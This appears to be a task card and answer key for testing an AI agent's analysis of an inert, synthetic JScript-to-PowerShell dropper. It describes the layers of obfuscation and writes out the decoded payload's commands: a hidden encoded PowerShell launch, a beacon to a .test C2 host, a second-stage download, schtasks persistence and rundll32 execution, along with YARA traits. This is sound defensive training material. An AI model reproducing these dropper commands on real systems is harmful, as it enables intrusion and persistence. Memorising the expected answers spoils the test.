# Demo 02: Obfuscated attack script

Peel an obfuscated JScript -> PowerShell dropper layer by layer, without running it, and pull out the IOCs.

## Upload
`files/Invoice_Viewer.js` (5 KB)

## Prompt
> A user received this in a zip attachment. Don't run it. Deobfuscate it and tell me what it would do, with the IOCs.

Follow-up:
> Write a YARA rule that catches this family and test it against the file.

## A good answer contains
Layers and techniques:
1. **JScript for Windows Script Host** (T1059.007): junk "invoice" variables, `String.fromCharCode(code - 7)` decoder, a reversed
   string, and 42 base64 chunks that are each reversed and stored in shuffled order (index array `_0xi`) then joined (T1027).
   Decoded strings: `powershell`, `WScript.Shell`, `Run`; reversed string = ` -nop -w hidden -enc `.
2. It builds the command line **`powershell -nop -w hidden -enc <base64 UTF-16LE>`** (T1059.001, T1027 / encoded command,
   hidden window) meant for `WScript.Shell.Run(cmd, 0)`. In this sample that launch sits in a dead branch (`if (1 > 2)`).
3. Decoded PowerShell: `[Convert]::FromBase64String` + `[IO.Compression.GzipStream]` (Decompress) on a second blob (`$q='H4sI...'`),
   read with StreamReader (T1027 / T1140 deobfuscate at runtime). A real dropper would `IEX` it; this one `Write-Host`s it.
4. Final payload (plain PowerShell):
   - C2 beacon URL: `https://cdn-sync.invoice-viewer.test/api/v2/beacon` (POSTs `COMPUTERNAME|USERNAME`)
   - Second stage download (T1105): `Invoke-WebRequest` from `https://cdn-sync.invoice-viewer.test/static/upd.dll`
     to `%APPDATA%\Microsoft\Sync\upd.dll`
   - User-agent: `Mozilla/5.0 (Windows NT 10.0; Win64; x64; Trident/7.0; rv:11.0) like Gecko InvSync/2.4`
   - Mutex: `Global\IVW-7f3a9c21-sync` (single-instance check)
   - Persistence (T1053.005): `schtasks /create /f /sc onlogon /rl limited /tn "InvSync Update Helper" /tr "rundll32.exe %APPDATA%\Microsoft\Sync\upd.dll,DllRegisterServer"`
   - Execution via LOLBin (T1218.011): `rundll32.exe "%APPDATA%\Microsoft\Sync\upd.dll",DllRegisterServer`
   - Domain IOC: `cdn-sync.invoice-viewer.test`; file IOC: `upd.dll`; task name: `InvSync Update Helper`
   - Bonus: the agent notices all actions are inside `if ($false) { }` (inert training sample).
- ATT&CK: T1059.007, T1059.001, T1027 (+ T1140 acceptable), T1053.005, T1105, T1218.011 (T1566.001 for the zip delivery is a fair extra).
- Follow-up: a YARA rule on layer-1 traits (charcode-minus-offset decoder, `.split("").reverse().join("")`, `new ActiveXObject(`,
  reversed `cne- neddih w- pon-` or the +7 charcode run for `powershell`) that matches the file. Bonus if it tests a benign JS too.

## Tools it will likely use
Python (regex + base64 + gzip), binary-refinery (`b64 | u16`, `carve b64 | b64 | decompress`), maybe CyberChef-style recipes,
yara / yr for the follow-up, ATT&CK reference data for the IDs.

## Expected run time
1-3 minutes (follow-up YARA: about 1 minute).

## How it was made / safety
- `src/gen_dropper.py` (stdlib Python, deterministic) writes the file; `src/build.sh` rebuilds and validates everything in Docker.
- Inert by design at three levels: the JScript launch is dead code (`if (1 > 2)`), layer 3 only `Write-Host`s instead of `IEX`,
  and every action in layer 4 is inside `if ($false)`. Even forced to run, it only prints text.
- Only `.test` domains, no real URLs, no real brands.
- Validated: `src/validate.py` peels all 4 layers statically (python:3.12 container) and asserts every IOC above (14/14 PASS);
  binary-refinery (pip in python:3.12-slim) independently decodes layer 2 -> 3 -> 4 and greps the IOCs; `src/yara_check.py`
  compiles an example rule with yara-python: hits the sample, misses a benign JS; `node --check` confirms valid JScript syntax and
  node rebuilds the same 3183-char command line.
